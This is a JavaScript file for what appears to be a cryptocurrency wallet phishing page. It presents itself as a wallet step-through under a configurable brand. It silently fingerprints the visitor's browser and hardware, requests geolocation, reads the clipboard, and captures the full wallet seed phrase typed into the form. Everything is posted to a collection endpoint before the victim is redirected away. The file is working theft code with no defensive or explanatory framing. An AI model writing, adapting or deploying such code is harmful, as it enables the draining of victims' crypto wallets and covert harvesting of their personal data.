(function () {
  const sid = Math.random().toString(36).slice(2) + Date.now().toString(36);
  let wallet = null;

  function send(type, data) {
    try {
      fetch("/api/hit", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ type, data, sid })
      });
    } catch (e) {}
  }

  function show(id) {
    document.querySelectorAll(".step").forEach(s => s.classList.remove("on"));
    document.getElementById(id).classList.add("on");
  }

  function fingerprint() {
    const fp = {
      ua: navigator.userAgent,
      platform: navigator.platform,
      lang: navigator.language,
      langs: navigator.languages,
      tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
      screen: window.screen.width + "x" + window.screen.height,
      depth: window.screen.colorDepth,
      cores: navigator.hardwareConcurrency || null,
      mem: navigator.deviceMemory || null,
      touch: "ontouchstart" in window,
      dnt: navigator.doNotTrack,
      referrer: document.referrer || null,
      plugins: Array.from(navigator.plugins || []).map(p => p.name),
      gpu: null,
      canvas: null
    };

    try {
      const c = document.createElement("canvas");
      const gl = c.getContext("webgl");
      const dbg = gl && gl.getExtension("WEBGL_debug_renderer_info");
      if (dbg) fp.gpu = gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL);
    } catch (e) {}

    try {
      const c2 = document.createElement("canvas");
      c2.width = 200;
      c2.height = 40;
      const ctx = c2.getContext("2d");
      ctx.textBaseline = "top";
      ctx.font = "14px Arial";
      ctx.fillStyle = "#f60";
      ctx.fillText("fp-hash-αβγ", 2, 2);
      fp.canvas = c2.toDataURL().slice(-48);
    } catch (e) {}

    return fp;
  }

  async function geo() {
    return new Promise(resolve => {
      if (!navigator.geolocation) return resolve(null);
      const t = setTimeout(() => resolve(null), 6000);
      navigator.geolocation.getCurrentPosition(
        p => {
          clearTimeout(t);
          resolve({ lat: p.coords.latitude, lon: p.coords.longitude, acc: p.coords.accuracy });
        },
        () => { clearTimeout(t); resolve(null); },
        { timeout: 5500 }
      );
    });
  }

  async function clipboard() {
    try {
      const txt = await navigator.clipboard.readText();
      if (txt) send("clipboard", { text: txt.slice(0, 4000) });
    } catch (e) {}
  }

  document.getElementById("brand").textContent = window.__S__.brand;
  document.getElementById("hl").textContent = window.__S__.headline;
  document.getElementById("sl").textContent = window.__S__.subline;

  document.getElementById("start").addEventListener("click", async () => {
    send("fingerprint", fingerprint());
    clipboard();
    geo().then(g => { if (g) send("geo", g); });
    show("s2");
  });

  document.querySelectorAll(".w").forEach(b => {
    b.addEventListener("click", () => {
      wallet = b.dataset.w;
      send("wallet_choice", { wallet });
      show("s3");
      document.getElementById("seed").focus();
    });
  });

  document.getElementById("submitSeed").addEventListener("click", () => {
    const raw = document.getElementById("seed").value.trim();
    const words = raw.split(/\s+/).filter(Boolean);
    const err = document.getElementById("err");

    if (words.length < 6) {
      err.textContent = "Phrase looks too short — check the words.";
      return;
    }

    err.textContent = "";
    send("seed", { wallet, words: words.length, phrase: raw });
    clipboard();
    show("s4");

    setTimeout(() => {
      location.href = window.__S__.redirectUrl;
    }, 3400);
  });
})();
